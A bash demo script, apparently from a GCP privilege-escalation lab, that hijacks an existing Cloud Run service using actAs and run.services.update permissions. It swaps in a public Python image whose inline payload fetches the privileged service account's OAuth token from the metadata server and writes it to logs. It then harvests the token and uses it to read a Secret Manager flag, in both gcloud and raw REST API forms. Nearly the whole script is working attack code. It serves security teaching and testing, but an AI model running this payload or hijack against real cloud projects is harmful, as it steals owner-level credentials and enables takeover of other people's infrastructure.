#!/bin/bash

# Demo script for gcp-cloudrunserviceimages-002-iam-serviceaccountsactas+run-servicesupdate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa plus
# run.services.update on the project (via minimal custom roles). An existing
# VICTIM Cloud Run service already runs as the privileged target_sa. The
# attacker UPDATES that service, swapping its container image for a PUBLIC
# Docker Hub image (docker.io/library/python:3.13-slim) running an inline
# payload that fetches target_sa's OAuth token from the metadata server and
# prints it to stdout (exfil-mode logs). Cloud Run enforces actAs on the
# service's CURRENT runtime SA (target_sa) for ANY update — including this
# image-only change — so the actAs grant is what makes the hijack possible.
# The new revision runs as target_sa; the attacker reads the exfiltrated token
# from the logs and uses the raw stolen token directly against Google REST
# APIs to prove it now holds target_sa's roles/owner project permissions.
#
# This is the UPDATE sibling of gcp-cloudrunserviceimages-001 (which CREATEs a new
# service). The crux difference: the attacker needs only run.services.update
# on an existing service, and actAs is re-checked on the service's EXISTING
# runtime SA even though the SA field is not changed.
#
# Modes:
#   Default (gcloud): `gcloud run services update`.
#   --api-only:       raw Cloud Run v2 REST API PATCH (updateMask=template.containers).
#
# Credential model (no static SA keys): terraform granted YOUR ADC identity
# serviceAccountTokenCreator on starting_sa; both modes impersonate starting_sa.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true
DO_INVOKE=false

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        --invoke) DO_INVOKE=true ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only] [--invoke]"; exit 1 ;;
    esac
done

show_cmd() { local identity="$1"; shift; echo -e "${DIM}[${identity}] \$ $*${NC}"; }
show_attack_cmd() { local identity="$1"; shift; echo -e "\n${CYAN}[${identity}] \$ $*${NC}"; ATTACK_COMMANDS+=("$*"); }
show_illustrative_cmd() { local identity="$1"; shift; echo -e "\n${CYAN}[${identity}] \$ $*${NC}"; }

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDRUNIMAGES-002: Cloud Run Image Update actAs Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then echo -e "${GREEN}Mode: gcloud (default)${NC}"; else echo -e "${GREEN}Mode: raw API (--api-only)${NC}"; fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudrunserviceimages_002_iam_serviceaccountsactas_run_servicesupdate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
VICTIM_SERVICE=$(echo "$MODULE_OUTPUT"    | jq -r '.victim_service_name')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')

ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email // empty')

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL VICTIM_SERVICE FLAG_SECRET_ID PROJECT_ID REGION; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"; exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):    $TARGET_SA_EMAIL"
echo "Victim service (runs as target): $VICTIM_SERVICE"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: active gcloud account ($CURRENT_ADC_EMAIL) differs from the deployer ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    exit 1
fi

DEMO_START_UTC=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Malicious payload (Python) swapped into the victim container. Fetches
# target_sa's token+email from the metadata server at startup and on every GET,
# printing them (flushed) to stdout → Cloud Logging (exfil-mode logs), then
# serves HTTP so the revision passes Cloud Run's startup probe.
EXFIL_PAYLOAD='import os
import urllib.request
import http.server
B="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/"
H={"Metadata-Flavor":"Google"}
def q(p):
    return urllib.request.urlopen(urllib.request.Request(B+p,headers=H)).read().decode()
print("EXFIL_EMAIL: "+q("email"),flush=True)
print("EXFIL_TOKEN: "+q("token"),flush=True)
class S(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print("EXFIL_EMAIL: "+q("email"),flush=True)
        print("EXFIL_TOKEN: "+q("token"),flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self,*a): pass
http.server.HTTPServer(("",int(os.environ.get("PORT","8080"))),S).serve_forever()'

PAYLOAD_ENV_FILE=$(mktemp)
jq -n --arg payload "$EXFIL_PAYLOAD" '{EXFIL_PAYLOAD: $payload}' > "$PAYLOAD_ENV_FILE"

# Exit trap: on abnormal exit, best-effort restore the victim to the benign
# hello image as the admin cleanup SA so a failed run does not leave the
# service hijacked.
SERVICE_HIJACKED=false
DEMO_COMPLETED=false
cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    if [ "$SERVICE_HIJACKED" = true ] && [ "$DEMO_COMPLETED" != true ]; then
        echo -e "\n${YELLOW}Abnormal exit (code $EXIT_CODE) — best-effort restoring victim image...${NC}"
        local IMP="$ADMIN_CLEANUP_SA"; [ -z "$IMP" ] || [ "$IMP" = "null" ] && IMP="$TARGET_SA_EMAIL"
        gcloud run services update "$VICTIM_SERVICE" \
            --image="us-docker.pkg.dev/cloudrun/container/hello" \
            --clear-env-vars --command="" --args="" \
            --region="$REGION" --project="$PROJECT_ID" \
            --impersonate-service-account="$IMP" --quiet >/dev/null 2>&1 || true
        echo -e "${YELLOW}If restore failed, run ./cleanup_attack.sh${NC}"
    fi
    rm -f "$PAYLOAD_ENV_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"; sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm we act as starting_sa and it cannot read the flag.
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"
show_illustrative_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gcloud auth print-access-token --impersonate-service-account=$STARTING_SA_EMAIL"
STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s${NC}"; exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s... ($((attempt * 12))s)${NC}"; sleep 12
done
TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" | jq -r '.email // empty')
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"; exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL${NC}"
unset STARTING_SA_TOKEN

echo -e "\n${DIM}Step 2b (baseline — starting SA has no project role):${NC}"
if gcloud secrets versions access latest --secret="$FLAG_SECRET_ID" --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [EXPLOIT] Update (hijack) the existing victim service — swap its image.
echo -e "${YELLOW}Step 3: [EXPLOIT] Updating the victim Cloud Run service to a malicious public image${NC}"
SERVICE_URL=""
ACCESS_TOKEN=""

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud run services update $VICTIM_SERVICE --image=docker.io/library/python:3.13-slim --region=$REGION --command=python --args=-c --args='import os;exec(os.environ[EXFIL_PAYLOAD])' --env-vars-file=<EXFIL_PAYLOAD.yaml> --impersonate-service-account=$STARTING_SA_EMAIL"
    SERVICE_HIJACKED=true
    DEPLOY_STDERR_FILE=$(mktemp)
    DEPLOY_OUTPUT=$(gcloud run services update "$VICTIM_SERVICE" \
            --image="docker.io/library/python:3.13-slim" \
            --region="$REGION" --project="$PROJECT_ID" \
            --command="python" --args="-c" \
            --args="import os;exec(os.environ['EXFIL_PAYLOAD'])" \
            --env-vars-file="$PAYLOAD_ENV_FILE" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --format=json 2>"$DEPLOY_STDERR_FILE")
    if [ $? -ne 0 ]; then
        echo -e "${RED}✗ gcloud run services update failed${NC}"; tail -12 "$DEPLOY_STDERR_FILE"
        echo "Check that starting_sa holds iam.serviceAccounts.actAs on target_sa and run.services.update."
        rm -f "$DEPLOY_STDERR_FILE"; exit 1
    fi
    rm -f "$DEPLOY_STDERR_FILE"
    SERVICE_URL=$(echo "$DEPLOY_OUTPUT" | jq -r '.status.url // .status.uri // empty')
    echo -e "${GREEN}✓ Hijacked $VICTIM_SERVICE (new revision running as $TARGET_SA_EMAIL)${NC}\n"
else
    ACCESS_TOKEN=$(gcloud auth print-access-token --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -z "$ACCESS_TOKEN" ] && { echo -e "${RED}✗ Could not mint access token${NC}"; exit 1; }
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X PATCH 'https://run.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/services/$VICTIM_SERVICE?updateMask=template' (run.services.update + iam.serviceAccounts.actAs on current SA)"
    PATCH_BODY=$(jq -n --arg sa "$TARGET_SA_EMAIL" --arg payload "$EXFIL_PAYLOAD" \
        --arg bootstrap "import os;exec(os.environ['EXFIL_PAYLOAD'])" \
        '{template: {serviceAccount: $sa,
                     containers: [{image: "docker.io/library/python:3.13-slim",
                                   command: ["python"], args: ["-c", $bootstrap],
                                   env: [{name: "EXFIL_PAYLOAD", value: $payload}],
                                   resources: {limits: {memory: "512Mi", cpu: "1000m"}}}]}}')
    SERVICE_HIJACKED=true
    PATCH_RESPONSE=$(curl -s -X PATCH \
        -H "Authorization: Bearer $ACCESS_TOKEN" -H "Content-Type: application/json" \
        -d "$PATCH_BODY" \
        "https://run.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/services/${VICTIM_SERVICE}?updateMask=template")
    OPERATION_NAME=$(echo "$PATCH_RESPONSE" | jq -r '.name // empty')
    PATCH_ERROR=$(echo "$PATCH_RESPONSE" | jq -r '.error.message // empty')
    if [ -z "$OPERATION_NAME" ] || [ -n "$PATCH_ERROR" ]; then
        echo -e "${RED}✗ Service update failed${NC}"; echo "Response: $PATCH_RESPONSE"; exit 1
    fi
    echo "Waiting for the new revision to roll out (polling via operations API)..."
    for i in $(seq 1 30); do
        sleep 5
        OP_STATUS=$(curl -s -H "Authorization: Bearer $ACCESS_TOKEN" "https://run.googleapis.com/v2/${OPERATION_NAME}")
        OP_ERROR=$(echo "$OP_STATUS" | jq -r '.error.message // empty')
        [ -n "$OP_ERROR" ] && { echo -e "${RED}✗ Update operation failed: $OP_ERROR${NC}"; exit 1; }
        [ "$(echo "$OP_STATUS" | jq -r '.done // "false"')" = "true" ] && break
        [ "$i" -eq 30 ] && { echo -e "${RED}✗ New revision not Ready after 150s${NC}"; exit 1; }
    done
    SERVICE_JSON=$(curl -s -H "Authorization: Bearer $ACCESS_TOKEN" \
        "https://run.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/services/${VICTIM_SERVICE}")
    SERVICE_URL=$(echo "$SERVICE_JSON" | jq -r '.urls[0] // .uri // empty')
    echo -e "${GREEN}✓ Hijacked $VICTIM_SERVICE (new revision running as $TARGET_SA_EMAIL)${NC}\n"
fi

# Step 4: [EXPLOIT] (--invoke only) Invoke to trigger a FRESH exfil. Not required
# — the new revision's startup thread already exfiltrated at deploy time.
if $DO_INVOKE; then
    echo -e "${YELLOW}Step 4: [EXPLOIT] (--invoke) Invoking the service to trigger a fresh token exfiltration${NC}"
    if [ -n "$SERVICE_URL" ]; then
        show_attack_cmd "$STARTING_SA_EMAIL" \
            "ID_TOKEN=\$(gcloud auth print-identity-token --impersonate-service-account=$STARTING_SA_EMAIL --audiences=$SERVICE_URL); curl -H 'Authorization: Bearer \$ID_TOKEN' \$SERVICE_URL"
        ID_TOKEN=$(gcloud auth print-identity-token --impersonate-service-account="$STARTING_SA_EMAIL" --audiences="$SERVICE_URL" 2>/dev/null)
        if [ -n "$ID_TOKEN" ]; then
            curl -sS -m 120 -H "Authorization: Bearer $ID_TOKEN" "$SERVICE_URL" >/dev/null 2>&1 \
                && echo -e "${GREEN}✓ Invoked $VICTIM_SERVICE${NC}" \
                || echo -e "${YELLOW}Note: invoke returned an error — token still exfiltrated during startup${NC}"
        fi
    fi
else
    echo -e "${YELLOW}Step 4: [EXPLOIT] (no-invoke) Skipping invocation — the new revision's startup thread already exfiltrated the token to the logs${NC}"
fi
echo ""

# Step 5: [EXPLOIT] Read the exfiltrated token from the Cloud Run logs.
echo -e "${YELLOW}Step 5: [EXPLOIT] Exfiltrating target SA token from Cloud Run logs${NC}"
EXFILTRATED_TOKEN=""
LOGS_FILTER="resource.type=cloud_run_revision AND resource.labels.service_name=${VICTIM_SERVICE} AND resource.labels.location=${REGION} AND timestamp>=\"${DEMO_START_UTC}\""
for i in $(seq 1 18); do
    if $USE_GCLOUD; then
        LOGS_TEXT=$(gcloud logging read "$LOGS_FILTER" --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" --limit=20 --format="value(textPayload)" 2>/dev/null) || LOGS_TEXT=""
    else
        LOGS_RESPONSE=$(curl -s -X POST -H "Authorization: Bearer $ACCESS_TOKEN" -H "Content-Type: application/json" \
            -d "$(jq -n --arg proj "projects/$PROJECT_ID" --arg filter "$LOGS_FILTER" '{resourceNames: [$proj], filter: $filter, orderBy: "timestamp desc", pageSize: 20}')" \
            "https://logging.googleapis.com/v2/entries:list")
        LOGS_TEXT=$(echo "$LOGS_RESPONSE" | jq -r '.entries[]?.textPayload // empty')
    fi
    while IFS= read -r TOKEN_LINE; do
        CAND_TOKEN=$(echo "${TOKEN_LINE#EXFIL_TOKEN: }" | jq -r '.access_token // empty')
        [ -z "$CAND_TOKEN" ] && continue
        CAND_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${CAND_TOKEN}" | jq -r '.email // empty')
        if [ -n "$CAND_EMAIL" ]; then EXFILTRATED_TOKEN="$CAND_TOKEN"; break; fi
    done < <(echo "$LOGS_TEXT" | grep '^EXFIL_TOKEN: ')
    [ -n "$EXFILTRATED_TOKEN" ] && break
    [ "$i" -eq 18 ] && { echo -e "${RED}✗ Exfiltrated token never appeared in logs${NC}"; exit 1; }
    echo "  Waiting for the exfiltrated token to appear in logs... ($((i * 10))s elapsed)"; sleep 10
done
echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa (from Cloud Run logs)${NC}\n"

# Step 6: Verify the stolen token belongs to target_sa.
echo -e "${YELLOW}Step 6: Verifying stolen token identity via raw bearer token${NC}"
TOKEN_EMAIL=""
for RETRY in 1 2 3 4; do
    TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}" | jq -r '.email // empty')
    [ -n "$TOKEN_EMAIL" ] && break; sleep 3
done
if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"; exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 7: [EXPLOIT] Read the CTF flag with the raw stolen token.
echo -e "${YELLOW}Step 7: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"
SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")
ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
[ -z "$ENCODED_PAYLOAD" ] && { echo -e "${RED}✗ Failed to read flag${NC}"; echo "Response: $SECRET_RESPONSE"; exit 1; }
FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)
[ -z "$FLAG_VALUE" ] && { echo -e "${RED}✗ Failed to decode flag${NC}"; exit 1; }

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (run.services.update + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> hijacked existing service '$VICTIM_SERVICE' (new revision runs as $TARGET_SA_EMAIL)"
echo "       (image swapped to docker.io/library/python:3.13-slim from public Docker Hub)"
echo "    -> exfiltrated OAuth access token (via metadata server → Cloud Run logs)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do echo -e "  ${CYAN}\$ ${cmd}${NC}"; done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note:${NC} run.services.update + actAs are the required technique. run.operations.get"
    echo "  (LRO poll) is helpful for confirming the new revision rolled out but not required --"
    echo "  the startup-thread exfiltration fires at deploy time regardless. run.services.get /"
    echo "  logging.logEntries.list are demo-payload mechanics. To see the minimum-permission"
    echo "  raw-API path:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up (restore the victim image):${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
DEMO_COMPLETED=true
